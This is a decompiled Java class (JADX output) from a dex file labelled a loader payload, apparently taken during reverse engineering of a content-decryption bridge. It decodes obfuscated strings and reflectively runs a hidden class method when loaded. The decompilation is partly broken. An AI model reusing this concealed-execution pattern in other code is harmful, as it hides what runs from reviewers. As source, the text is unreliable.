package o;

/* JADX INFO: loaded from: C:\Users\wasak\Documents\Codex\2026-09-26\new-chat-2\work\cdm_bridge\build\loader_payloads\b-0.dex */
public class dST {
    private static final byte[] $$a = {13, -30, -31, -101, -60, 59, -12, 36};
    private static final int $$b = 16;
    static int b = 0;
    static int e = 1;

    /* JADX WARN: Code duplicated, block: B:10:0x0027  */
    /* JADX WARN: Code duplicated, block: B:8:0x001f  */
    /* JADX WARN: Unsupported multi-entry loop pattern (BACK_EDGE: B:10:0x0027 -> B:11:0x002b). Please report as a decompilation issue!!! */
    /*  JADX ERROR: JadxOverflowException in pass: RegionMakerVisitor
        jadx.core.utils.exceptions.JadxOverflowException: Regions count limit reached at block B:10:0x0027
        	at jadx.core.utils.ErrorsCounter.addError(ErrorsCounter.java:59)
        	at jadx.core.utils.ErrorsCounter.error(ErrorsCounter.java:31)
        	at jadx.core.dex.attributes.nodes.NotificationAttrNode.addError(NotificationAttrNode.java:19)
        */
    private static void a(short r5, short r6, short r7, java.lang.Object[] r8) {
        /*
            int r6 = r6 + 4
            int r5 = r5 * 12
            int r5 = 111 - r5
            int r7 = r7 * 4
            int r0 = 5 - r7
            byte[] r1 = o.dST.$$a
            byte[] r0 = new byte[r0]
            int r7 = 4 - r7
            r2 = 0
            if (r1 != 0) goto L17
            r4 = r5
            r5 = r7
            r3 = r2
            goto L2b
        L17:
            r3 = r2
        L18:
            byte r4 = (byte) r5
            r0[r3] = r4
            int r6 = r6 + 1
            if (r3 != r7) goto L27
            java.lang.String r5 = new java.lang.String
            r5.<init>(r0, r2)
            r8[r2] = r5
            return
        L27:
            int r3 = r3 + 1
            r4 = r1[r6]
        L2b:
            int r5 = r5 + r4
            int r5 = r5 + (-5)
            goto L18
        */
        throw new UnsupportedOperationException("Method not decompiled: o.dST.a(short, short, short, java.lang.Object[]):void");
    }

    public static native long c(String str);

    static {
        byte b2 = (byte) 0;
        byte b3 = (byte) (b2 - 1);
        try {
            Object[] objArr = new Object[1];
            a(b2, b3, (byte) (b3 + 1), objArr);
            Class<?> cls = Class.forName((String) objArr[0]);
            byte b4 = (byte) 1;
            byte b5 = (byte) (b4 + 2);
            Object[] objArr2 = new Object[1];
            a(b4, b5, (byte) (b5 - 2), objArr2);
            cls.getMethod((String) objArr2[0], null).invoke(null, null);
            int i = 5 % 128;
            int i2 = 5 % 2;
        } catch (Throwable th) {
            Throwable cause = th.getCause();
            if (cause == null) {
                throw th;
            }
            throw cause;
        }
    }
}
